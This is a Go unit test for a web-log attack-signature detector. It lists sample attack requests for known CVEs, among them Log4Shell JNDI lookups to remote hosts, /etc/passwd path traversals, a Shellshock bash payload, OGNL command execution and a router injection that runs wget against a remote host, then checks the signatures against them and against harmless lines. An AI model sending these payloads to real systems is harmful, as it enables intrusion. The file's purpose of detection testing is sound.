package cve

import (
	"strings"
	"testing"
)

// Each signature catches a real attempt as web servers log it, and none of them fire
// on ordinary traffic.
func TestSignatures(t *testing.T) {
	attacks := map[string]string{
		"Log4Shell JNDI lookup":                       `GET /?x=${jndi:ldap://203.0.113.9:1389/a} HTTP/1.1" 404 "${${lower:j}ndi:rmi://x/y}"`,
		"Log4Shell JNDI lookup (URL-encoded)":         `GET /search?q=%24%7Bjndi%3Aldap%3A%2F%2Fevil%2Fa%7D HTTP/1.1`,
		"Apache HTTP Server path traversal":           `GET /cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd HTTP/1.1" 400`,
		"Apache HTTP Server path traversal (icons)":   `GET /icons/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1" 400`,
		"PHPUnit eval-stdin.php":                      `POST /vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php HTTP/1.1" 404`,
		"Shellshock function definition":              `GET /cgi-bin/status HTTP/1.1" 404 "-" "() { :; }; /bin/bash -c 'id'"`,
		"FortiOS SSL VPN path traversal":              `GET /remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession HTTP/1.1`,
		"Citrix ADC path traversal":                   `GET /vpn/../vpns/cfg/smb.conf HTTP/1.1`,
		"Ivanti Connect Secure authentication bypass": `GET /api/v1/totp/user-backup-code/../../system/system-information HTTP/1.1`,
		"GPON router authentication bypass":           `POST /GponForm/diag_Form?images/ HTTP/1.1`,
		"F5 BIG-IP iControl REST command":             `POST /mgmt/tm/util/bash HTTP/1.1" 401`,
		"F5 BIG-IP TMUI path traversal":               `GET /tmui/login.jsp/..;/tmui/locallb/workspace/fileRead.jsp?fileName=/etc/passwd HTTP/1.1`,
		"TP-Link Archer command injection":            `POST /cgi-bin/luci/;stok=/locale?form=country HTTP/1.1`,
		"Pulse Connect Secure file read":              `GET /dana-na/../dana/html5acc/guacamole/../../../../../../etc/passwd?/dana/html5acc/guacamole/ HTTP/1.1`,
		"Laravel Ignition execute-solution":           `POST /_ignition/execute-solution HTTP/1.1" 405`,
		"Drupalgeddon2":                               `POST /user/register?element_parents=account/mail/%23value&ajax_form=1&_wrapper_format=drupal_ajax HTTP/1.1`,
		"Spring4Shell class loader":                   `POST /app?class.module.classLoader.resources.context.parent.pipeline.first.pattern=x HTTP/1.1`,
		"WebLogic wls-wsat":                           `POST /wls-wsat/CoordinatorPortType HTTP/1.1" 404`,
		"WebLogic async response service":             `POST /_async/AsyncResponseService HTTP/1.1" 404`,
		"Confluence template injection":               `POST /template/aui/text-inline.vm HTTP/1.1" 200`,
		"Exchange ProxyShell":                         `GET /autodiscover/autodiscover.json?@evil.com/mapi/nspi/?&Email=autodiscover/autodiscover.json%3F@evil.com HTTP/1.1`,
		"Exchange ProxyNotShell":                      `GET /autodiscover/autodiscover.json?a@b.com/owa/&Email=autodiscover/autodiscover.json?a@b.com/Powershell HTTP/1.1`,
		"MOVEit Transfer moveitisapi":                 `POST /moveitisapi/moveitisapi.dll?action=m2 HTTP/1.1`,
		"PHP-CGI argument injection":                  `POST /php-cgi/php-cgi.exe?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input HTTP/1.1`,
		"ThinkPHP invokefunction":                     `GET /index.php?s=/Index/\think\app/invokefunction&function=call_user_func_array&vars[0]=md5 HTTP/1.1`,
		"DrayTek Vigor command injection":             `POST /cgi-bin/mainfunction.cgi?action=login&keyPath=%27%0A%2fbin%2fsh HTTP/1.1`,
		"NETGEAR router command injection":            `GET /cgi-bin/;cd${IFS}/var/tmp;wget${IFS}http://x/y HTTP/1.1`,
		"Confluence OGNL injection":                   `GET /%24%7B%28%23a%3D%40org.apache.commons.io.IOUtils%40toString%28%40java.lang.Runtime%40getRuntime%28%29.exec%28%22id%22%29%29%7D/ HTTP/1.1`,
	}
	names := map[string]bool{}
	for _, sig := range Signatures {
		names[sig.Name] = true
		line, ok := attacks[sig.Name]
		if !ok {
			t.Errorf("no attack example for %q", sig.Name)
			continue
		}
		if !strings.Contains(strings.ToLower(line), sig.Literal) || !sig.Re.MatchString(line) {
			t.Errorf("%q doesn't catch %q", sig.Name, line)
		}
		for _, id := range sig.CVEs {
			if !ID.MatchString(id) {
				t.Errorf("%q: bad CVE id %q", sig.Name, id)
			}
		}
	}
	for name := range attacks {
		if !names[name] {
			t.Errorf("example for a signature that doesn't exist: %q", name)
		}
	}
	harmless := []string{
		`203.0.113.7 - - [10/Dec/2026:10:00:00 +0000] "GET /index.html HTTP/1.1" 200 5120 "-" "Mozilla/5.0"`,
		`GET /cgi-bin/status.cgi HTTP/1.1" 200`,
		`GET /icons/apache_pb.png HTTP/1.1" 200`,
		`template: ${user} logged in from ${ip}`,
		`echo "${HOME}" and ${adjoining_index:-0}`,
		`function f() { return 1; }; f()`,
		`GET /api/v1/users/42 HTTP/1.1" 200`,
		`GET /autodiscover/autodiscover.xml HTTP/1.1" 200`,
		`config reloaded: classLoaderCacheSize=64`,
		`Accepted password for alice from 10.0.0.4 port 51234 ssh2`,
		`GET /search?q=%ADvanced HTTP/1.1" 200`,
		`{"msg":"cache miss","path":"/mgmt/tm/sys/version"}`,
	}
	for _, l := range harmless {
		for _, sig := range Signatures {
			if strings.Contains(strings.ToLower(l), sig.Literal) && sig.Re.MatchString(l) {
				t.Errorf("%q fires on harmless %q", sig.Name, l)
			}
		}
	}
}
